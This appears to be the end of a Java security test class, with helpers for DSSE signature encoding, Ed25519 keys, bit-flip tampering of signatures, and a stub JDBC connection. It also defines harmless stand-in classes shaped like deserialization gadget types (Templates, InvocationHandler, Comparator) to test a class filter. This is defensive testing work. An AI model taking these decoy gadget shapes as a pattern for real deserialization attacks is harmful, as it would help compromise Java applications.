    private static byte[] buildDssePae(String payloadType, byte[] payload) {
        byte[] typeBytes = payloadType.getBytes(StandardCharsets.UTF_8);
        byte[] prefix =
                ("DSSEv1 " + typeBytes.length + " ").getBytes(StandardCharsets.UTF_8);
        byte[] middle = (" " + payload.length + " ").getBytes(StandardCharsets.UTF_8);
        byte[] out =
                new byte[prefix.length + typeBytes.length + middle.length + payload.length];
        int pos = 0;
        System.arraycopy(prefix, 0, out, pos, prefix.length);
        pos += prefix.length;
        System.arraycopy(typeBytes, 0, out, pos, typeBytes.length);
        pos += typeBytes.length;
        System.arraycopy(middle, 0, out, pos, middle.length);
        pos += middle.length;
        System.arraycopy(payload, 0, out, pos, payload.length);
        return out;
    }

    private static byte[] extractRawEd25519PublicKey(byte[] x509Encoded) {
        if (x509Encoded.length < 32) {
            throw new IllegalArgumentException("Unexpected Ed25519 X.509 key length");
        }
        return Arrays.copyOfRange(x509Encoded, x509Encoded.length - 32, x509Encoded.length);
    }

    private static String tamperBase64Field(String json, String fieldPrefix) {
        int start = json.indexOf(fieldPrefix);
        assertTrue(start >= 0);
        int valStart = start + fieldPrefix.length();
        int valEnd = json.indexOf('"', valStart);
        byte[] decoded = Base64.getDecoder().decode(json.substring(valStart, valEnd));
        decoded[0] ^= 0x01;
        String corrupted = Base64.getEncoder().encodeToString(decoded);
        return json.substring(0, valStart) + corrupted + json.substring(valEnd);
    }

    private static String escapeJson(String s) {
        return s.replace("\\", "\\\\").replace("\"", "\\\"");
    }

    private static String sha256Hex(byte[] data) throws Exception {
        return toLowerHex(MessageDigest.getInstance("SHA-256").digest(data));
    }

    private static String toLowerHex(byte[] bytes) {
        char[] hex = "0123456789abcdef".toCharArray();
        char[] out = new char[bytes.length * 2];
        for (int i = 0; i < bytes.length; i++) {
            int v = bytes[i] & 0xFF;
            out[i * 2] = hex[v >>> 4];
            out[i * 2 + 1] = hex[v & 0x0F];
        }
        return new String(out);
    }

    private static byte[] serializeObject(Object obj) throws Exception {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(baos)) {
            oos.writeObject(obj);
        }
        return baos.toByteArray();
    }

    private static final class InMemoryClassLoader extends ClassLoader {
        InMemoryClassLoader(ClassLoader parent) {
            super(parent);
        }

        Class<?> define(String binaryName, byte[] bytecode) {
            return defineClass(binaryName, bytecode, 0, bytecode.length);
        }
    }

    private static final class BenignOrderDto implements Serializable {
        private static final long serialVersionUID = 1L;
        final String orderId;

        BenignOrderDto(String orderId) {
            this.orderId = orderId;
        }
    }

    /**
     * Innocent-sounding class name that implements {@link javax.xml.transform.Templates} to verify
     * real runtime interface hierarchy walking during {@code ObjectInputStream.resolveClass}.
     */
    private static final class InnocentNamedTemplatesGadget implements Templates, Serializable {
        private static final long serialVersionUID = 1L;

        @Override
        public Transformer newTransformer() {
            return null;
        }

        @Override
        public Properties getOutputProperties() {
            return new Properties();
        }
    }

    private static final class InnocentNamedInvocationHandler
            implements InvocationHandler, Serializable {
        private static final long serialVersionUID = 1L;

        @Override
        public Object invoke(Object proxy, Method method, Object[] args) {
            return null;
        }
    }

    private static final class CustomGadgetComparator implements Comparator<String>, Serializable {
        private static final long serialVersionUID = 1L;

        @Override
        public int compare(String a, String b) {
            return a.compareTo(b);
        }
    }

    private static Connection createStubJdbcConnection() {
        PreparedStatement stubPs =
                (PreparedStatement)
                        Proxy.newProxyInstance(
                                PreparedStatement.class.getClassLoader(),
                                new Class<?>[] {PreparedStatement.class},
                                (p, m, a) -> defaultReturnValue(m.getReturnType()));
        Statement stubSt =
                (Statement)
                        Proxy.newProxyInstance(
                                Statement.class.getClassLoader(),
                                new Class<?>[] {Statement.class},
                                (p, m, a) -> defaultReturnValue(m.getReturnType()));
        return (Connection)
                Proxy.newProxyInstance(
                        Connection.class.getClassLoader(),
                        new Class<?>[] {Connection.class},
                        (p, m, a) -> {
                            if ("prepareStatement".equals(m.getName())) {
                                return stubPs;
                            }
                            if ("createStatement".equals(m.getName())) {
                                return stubSt;
                            }
                            return defaultReturnValue(m.getReturnType());
                        });
    }

    private static Object defaultReturnValue(Class<?> returnType) {
        if (returnType == boolean.class) {
            return Boolean.FALSE;
        }
        if (returnType == int.class) {
            return 0;
        }
        if (returnType == long.class) {
            return 0L;
        }
        return null;
    }
}
